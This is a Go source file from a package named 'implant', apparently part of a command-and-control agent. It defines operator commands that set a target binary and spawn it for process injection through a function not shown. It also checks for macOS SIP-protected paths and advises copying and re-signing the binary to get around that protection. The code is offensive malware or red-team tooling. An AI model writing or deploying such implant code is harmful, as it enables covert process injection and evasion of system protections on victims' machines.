package implant

import (
	"fmt"
	"os"
	"runtime"
	"strings"
	"time"
)


type rspawnState struct {
	cmdline []string
	pid     int
	started time.Time
	proc    *os.Process
	exited  bool
}




func rspawnToCommand(a *agent, args []string) (string, error) {
	if a == nil {
		return "", fmt.Errorf("rspawnto: agent state unavailable")
	}
	if len(args) == 0 {
		a.mu.Lock()
		defer a.mu.Unlock()
		if len(a.rspawnTo) == 0 {
			return "rspawnto: not set", nil
		}
		return "rspawnto: " + strings.Join(a.rspawnTo, " "), nil
	}

	path := args[0]
	if _, err := os.Stat(path); err != nil {
		return "", fmt.Errorf("rspawnto: %s: %w", path, err)
	}

	cmdline := append([]string(nil), args...)
	a.mu.Lock()
	a.rspawnTo = cmdline
	a.mu.Unlock()
	return "", nil
}


func rspawnCommand(a *agent, args []string) (string, error) {
	if a == nil {
		return "", fmt.Errorf("rspawn: agent state unavailable")
	}
	a.mu.Lock()
	cmdline := append([]string(nil), a.rspawnTo...)
	existing := a.rspawn != nil && !a.rspawn.exited
	a.mu.Unlock()

	if len(cmdline) == 0 {
		return "", fmt.Errorf("rspawn: no spawn target; use: rspawnto <path> [args...]")
	}
	if existing {
		return "", fmt.Errorf("rspawn: already running (use 'kill' to stop first)")
	}
	if _, err := os.Stat(cmdline[0]); err != nil {
		return "", fmt.Errorf("rspawn: target not found: %w", err)
	}
	if runtime.GOOS == "darwin" && isProtectedPath(cmdline[0]) {
		return "", fmt.Errorf("rspawn: %s is SIP-protected; copy to /tmp and re-sign", cmdline[0])
	}


	return rspawnInjectReal(a)
}

func isProtectedPath(path string) bool {
	for _, base := range []string{"/bin/", "/sbin/", "/usr/bin/", "/usr/sbin/", "/System/"} {
		if strings.HasPrefix(path, base) {
			return true
		}
	}
	return false
}
